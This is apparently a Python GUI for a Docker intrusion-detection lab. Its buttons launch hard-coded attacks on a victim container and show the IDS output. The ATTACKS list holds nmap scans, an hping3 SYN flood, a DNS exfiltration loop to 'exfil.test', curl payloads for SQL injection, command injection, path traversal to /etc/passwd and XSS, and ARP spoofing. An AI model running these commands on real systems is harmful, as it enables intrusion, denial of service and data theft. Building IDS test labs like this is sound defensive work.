import subprocess
import threading
import tkinter as tk
from tkinter import scrolledtext

# Settings

VICTIM_IP  = "172.28.0.2"
GATEWAY_IP = "172.28.0.1"

# Each attack: (button label, shell command to run inside the attacker container)
ATTACKS = [
    ("Nmap SYN scan",
     f"nmap -sS -T4 --top-ports 1000 {VICTIM_IP}"),

    ("Nmap full port sweep",
     f"nmap -sS -p- -T4 {VICTIM_IP}"),

    ("SYN flood (hping3)",
     f"hping3 -S -i u100 -p 80 -c 5000 {VICTIM_IP}"),

    ("DNS exfiltration",
     "for i in $(seq 1 20); do "
     "label=$(head -c 30 /dev/urandom | base32 | tr -d = | tr A-Z a-z | cut -c1-50); "
     f"dig @{VICTIM_IP} ${{label}}.exfil.test +short +tries=1 +time=1 || true; done"),

    ("Malicious payload (curl)",
     f"curl -s -m 2 'http://{VICTIM_IP}/search?q=union+select+*+from+users--' || true; "
     f"curl -s -m 2 'http://{VICTIM_IP}/?cmd=/bin/bash' || true; "
     f"curl -s -m 2 'http://{VICTIM_IP}/../../../../etc/passwd' || true; "
     f"curl -s -m 2 'http://{VICTIM_IP}/?xss=<script>alert(1)</script>' || true"),

    ("ARP spoof burst",
     f"timeout 5 arpspoof -i eth0 -t {VICTIM_IP} {GATEWAY_IP} || true"),
]

# Hide the black cmd window that pops up on Windows for every subprocess
NO_WINDOW = getattr(subprocess, "CREATE_NO_WINDOW", 0)


def log(text):
    """Append a line to the log panel."""
    log_box.configure(state="normal")
    log_box.insert("end", text + "\n")
    log_box.see("end")
    log_box.configure(state="disabled")


def run_in_background(target):
    """Run a function in a background thread so the GUI doesn't freeze."""
    threading.Thread(target=target, daemon=True).start()


def start_lab():
    """Build (if needed) and start all containers, then stream IDS logs."""
    log("[*] Starting lab... (this may take a minute)")

    def worker():
        result = subprocess.run(
            ["docker", "compose", "up", "-d", "--build"],
            capture_output=True, text=True, creationflags=NO_WINDOW,
        )
        if result.returncode == 0:
            log("[+] Lab is up.")
            stream_ids_logs()
        else:
            log("[!] Failed to start lab:")
            log(result.stderr)

    run_in_background(worker)


def stop_lab():
    """Tear down all containers."""
    log("[*] Stopping lab...")

    def worker():
        subprocess.run(
            ["docker", "compose", "down"],
            capture_output=True, text=True, creationflags=NO_WINDOW,
        )
        log("[+] Lab stopped.")

    run_in_background(worker)


def run_attack(label, command):
    """Run an attack command inside the attacker container."""
    log(f"\n[>] Running: {label}")

    def worker():
        subprocess.run(
            ["docker", "exec", "attacker", "bash", "-c", command],
            creationflags=NO_WINDOW,
        )
        log(f"[<] {label} finished.")

    run_in_background(worker)


def stream_ids_logs():
    """Follow the IDS container's output and pipe it into the log box."""
    def worker():
        process = subprocess.Popen(
            ["docker", "logs", "-f", "--tail", "20", "ids"],
            stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            text=True, creationflags=NO_WINDOW,
        )
        for line in process.stdout:
            import re
            clean = re.sub(r"\x1b\[[0-9;]*m", "", line.rstrip())
            log(clean)

    run_in_background(worker)

window = tk.Tk()
window.title("IDS Lab")
window.geometry("800x600")

# Row 1: lab control buttons
control_frame = tk.Frame(window)
control_frame.pack(pady=10)

tk.Button(control_frame, text="Start lab", width=15,
          command=start_lab).pack(side="left", padx=5)
tk.Button(control_frame, text="Stop lab", width=15,
          command=stop_lab).pack(side="left", padx=5)

# Row 2: attack buttons (two rows of three)
attack_frame = tk.Frame(window)
attack_frame.pack(pady=5)

for index, (label, command) in enumerate(ATTACKS):
    row, col = divmod(index, 3)
    tk.Button(
        attack_frame, text=label, width=22,
        command=lambda l=label, c=command: run_attack(l, c),
    ).grid(row=row, column=col, padx=4, pady=4)

# Row 3: log panel
tk.Label(window, text="IDS output:").pack(anchor="w", padx=10, pady=(10, 0))

log_box = scrolledtext.ScrolledText(
    window, height=20, bg="black", fg="white",
    font=("Consolas", 10), state="disabled",
)
log_box.pack(fill="both", expand=True, padx=10, pady=5)

log("Ready. Click 'Start lab' to begin.")

window.mainloop()